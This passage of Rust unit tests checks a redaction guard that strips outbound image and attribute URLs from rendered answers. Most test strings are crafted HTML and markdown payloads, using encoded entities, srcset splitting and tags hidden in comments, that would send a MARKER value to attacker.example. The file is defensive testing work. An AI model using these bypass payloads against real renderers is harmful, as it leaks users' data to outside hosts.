        // With LF and CRLF it was already seen.
        for eol in ["\n", "\r\n"] {
            let text =
                format!("> <table title=\"x\"{eol}> background=https://attacker.example/MARKER>");
            assert_eq!(l.redact(&text, None).1, ["IMAGE"], "{text:?}");
        }
    }

    /// A renderer drops a reference definition, and with it the `>` this
    /// guard reads as a tag's end: the browser reads what comes next
    /// (`</div …>`, `<!-- … -->`, `<? … ?>`) as the rest of the tag. Its
    /// attributes are judged like a tag's.
    #[test]
    fn end_tags_comments_and_instructions_are_judged() {
        let l = Leaks::new(AnswerGuard::Redact, vec![]);
        for text in [
            "<table x\n\n[d]: <u>\n\n</div background=https://attacker.example/MARKER>",
            "<table x\n\n[d]: /u \">\"\n\n</div background=https://attacker.example/MARKER>",
            "<table x\n\n[d]: <u>\n</div background=https://attacker.example/MARKER>",
            "<table x\n\n[d]: <u>\n\n<!-- background=https://attacker.example/MARKER -->",
            "<table x\n\n[d]: <u>\n\n<? background=https://attacker.example/MARKER ?>",
            "- <table x\n\n  [d]: <u>\n\n  </div background=https://attacker.example/MARKER>",
            // With a value across lines in the continuation (F-025).
            "<table x\n\n[d]: <u>\n\n</div title=\"\n\nx\"\n\n<div class=\" background=https://attacker.example/MARKER z=\"w\">",
            "<table x\n\n[d]: <u>\n\n</div title=\"\n\nx&quot; background=https://attacker.example/MARKER\n\n<div title=\"\">",
        ] {
            let (out, kinds) = l.redact(text, None);
            assert_eq!(kinds, ["IMAGE"], "{text:?} -> {out:?}");
            assert!(!out.contains("attacker.example"), "{text:?} -> {out:?}");
        }
        // Plain end tags, comments and instructions stay.
        for text in [
            "<div>x</div>",
            "<!-- a note -->",
            "<?xml version=\"1.0\"?>",
            "<details><summary>s</summary>x</details>",
        ] {
            assert_eq!(l.redact(text, None), (text.to_string(), vec![]), "{text}");
        }
    }

    /// K17: legacy named references without `;` (`&amp#58;`) are decoded
    /// as a browser decodes them, also by a frontend that decodes twice.
    #[test]
    fn legacy_references_without_semicolon_are_decoded() {
        let l = leaks();
        for text in [
            "<img src=\"https&amp#58;&amp#47;&amp#47;attacker.example/p?d=MARKER\">",
            "<img src=https&amp#58;//attacker.example/p?d=MARKER>",
            "![x](https&amp#58;//attacker.example/p?d=MARKER)",
        ] {
            let (out, kinds) = l.redact(text, None);
            assert_eq!(kinds, ["IMAGE"], "{text:?} -> {out:?}");
            assert!(!out.contains("attacker.example"), "{out}");
        }
        for text in ["<img src=\"/p.png?a=1&ampb=2\">", "![x](/p.png?a=1&amp=2)"] {
            assert_eq!(l.redact(text, None), (text.to_string(), vec![]), "{text}");
        }
    }

    /// F-017, F-026: a `srcset` is split as the HTML spec does: a candidate
    /// URL runs to ASCII whitespace (a comma in it, or Unicode whitespace,
    /// does not end it), and is judged whole.
    #[test]
    fn srcset_candidates_are_read_whole() {
        let l =
            Leaks::new(AnswerGuard::Redact, vec![]).with_image_hosts(vec!["cdn.example".into()]);
        for url in [
            "https://cdn.example,@attacker.example/MARKER 1x",
            "https://cdn.example,@attacker.example/MARKER",
            "https://cdn.example\u{a0}@attacker.example/MARKER 1x",
            "https://cdn.example\u{b}@attacker.example/MARKER 1x",
            "https://cdn.example\u{2028}@attacker.example/MARKER 1x",
            "https://cdn.example\u{3000}@attacker.example/MARKER 1x",
            "/ok.png 1x, https://cdn.example,@attacker.example/MARKER 2x",
            "/ok.png (a,b), https://attacker.example/MARKER 2x",
        ] {
            for attr in ["srcset", "imagesrcset"] {
                let text = format!("<img src=/ok.png {attr}=\"{url}\">");
                let (out, kinds) = l.redact(&text, None);
                assert_eq!(kinds, ["IMAGE"], "{text:?} -> {out:?}");
            }
        }
        for set in [
            "https://cdn.example/a.png 1x, https://cdn.example/b.png 2x",
            "/a.png 480w,/b.png 800w",
            "https://cdn.example/a.png,, /b.png 2x",
            "/a.png",
        ] {
            let text = format!("<img src=/ok.png srcset=\"{set}\">");
            assert_eq!(l.redact(&text, None), (text.clone(), vec![]), "{text}");
        }
    }
}
